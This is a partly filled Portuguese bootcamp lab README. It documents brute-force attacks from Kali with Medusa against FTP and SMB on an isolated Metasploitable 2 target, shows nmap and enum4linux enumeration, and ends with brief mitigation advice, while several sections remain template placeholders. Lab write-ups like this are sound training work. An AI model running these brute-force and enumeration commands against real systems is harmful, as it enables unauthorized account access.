# 🔐 Desafio de Projeto - Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

## 🎯 Objetivo
Documentar os estudos e testes realizados em ambiente controlado sobre ataques de força bruta e medidas de prevenção, como parte do **Bootcamp Santander Cibersegurança: do Zero à Prática** da [DIO](https://web.dio.me/track/bootcamp-santander-ciberseguranca-do-zero-a-pratica).

> ⚠️ **Aviso:** Todos os testes descritos foram realizados exclusivamente em ambiente de laboratório isolado para fins educacionais.

---

## 🖥️ Ambiente de Laboratório

- **Virtualizador:** VirtualBox
- **Tipo de Rede:** Host-Only (rede interna isolada)
- **Rede:** `[ex: 192.168.56.0/24]`

| Máquina (VM) | Função | Sistema Operacional | Endereço IP | Observações |
| :--- | :--- | :--- | :--- | :--- |
| **Kali Linux** | Máquina Atacante | Kali Linux | `[ex: 192.168.56.102]` | Ferramenta Medusa instalada |
| **Metasploitable 2** | Máquina Alvo | Ubuntu (vulnerável) | `[ex: 192.168.56.101]` | Serviços FTP, SMB e DVWA |

*(Opcional: adicione aqui um print da configuração de rede ou do `ifconfig`/`ip a`)*
`![Configuração do Ambiente](images/ambiente.png)`

---

## 🧪 Cenários Estudados

### 1. Serviço FTP
- **O que é:** *(explique brevemente o que é o protocolo FTP e por que senhas fracas são um risco)*
- **O que foi observado:** *(descreva o que você testou/aprendeu na aula)*
- **Evidência:** `![Teste FTP](images/ftp.png)`


Testar conectividade com o alvo (`ping.PNG`):
```bash
ping -c 3 192.168.56.101
```

Verificar portas abertas e versões dos serviços (`verificando portas abertas.PNG`):
```bash
nmap -sV -p 21,22,80,139,445 192.168.56.101
```

Criar wordlists para FTP (`Criando wordlists de usuários e senhas.PNG`):
```bash
echo -e "admin\nmsfadmin\nmaria\njoao\nroot" > usuários.txt
echo -e "123456\npassword\nmsfadmin\nadmin" > senhas.txt
```
Ataque de força bruta no FTP com Medusa (`encontrando senhas.PNG`):
```bash
medusa -h 192.168.56.101 -U usuários.txt -P senhas.txt -M ftp -t 10
```
Conectar via FTP (`conexão ftp.PNG` / `Acesso ftp bem sucedido.PNG`):
```bash
ftp 192.168.56.101
```

### 2. Formulário Web (DVWA)
- **O que é:** *(explique brevemente o que é o DVWA e como funciona a autenticação em formulários web)*
- **O que foi observado:** *(descreva o que você testou/aprendeu)*
- **Evidência:** `![Teste DVWA](images/dvwa.png)`

### 3. Serviço SMB
- **O que é:** *(explique brevemente o que é o SMB e o conceito de password spraying)*
- **O que foi observado:** *(descreva o que você testou/aprendeu)*
- **Evidência:** `![Teste SMB](images/smb.png)`

Enumerar usuários e salvar saída (`enumeração de usuários.PNG`):
```bash
enum4linux -a 192.168.56.101 | tee enum_users.txt
```

Visualizar arquivo de enumeração (`Visualizando arquivo criado com a saída da enumeração.PNG`):
```bash
less enum_users.txt
```

Criar wordlists para SMB (`Criando wordlists smb.PNG`):
```bash
echo -e "user\nroot\nbackup\nmsfadmin\ngames\nsshd\nsyslog" > smb_usuários.txt
echo -e "123456\npassword\nadmin\nWelcome123\nmsfadmin" > smb_senhas.txt
```

Ataque de força bruta no SMB com Medusa (`encontrando senhas smb.PNG`):
```bash
medusa -h 192.168.56.101 -U smb_usuários.txt -P smb_senhas.txt -M smbnt -t 2 -T 50
```

Listar compartilhamentos SMB com as credenciais encontradas (`Acesso smb bem sucedido.PNG`):
```bash
smbclient -L //192.168.56.101 -U msfadmin
```

---

## 🛡️ Medidas de Mitigação e Prevenção
- Uso de senhas fortes e políticas de complexidade.
- Limitação de tentativas de login (*rate limiting*) e bloqueio temporário de conta.
- Autenticação multifator (MFA).
- Desativar serviços ou portas que não estejam em uso.

---

## 📚 Aprendizados e Referências
- *(Liste aqui o que você aprendeu de mais importante neste desafio)*
- [Bootcamp Santander Cibersegurança: do Zero à Prática (DIO)](https://web.dio.me/track/bootcamp-santander-ciberseguranca-do-zero-a-pratica)
- [Documentação do Kali Linux](https://www.kali.org/)
- [DVWA](http://www.dvwa.co.uk/)
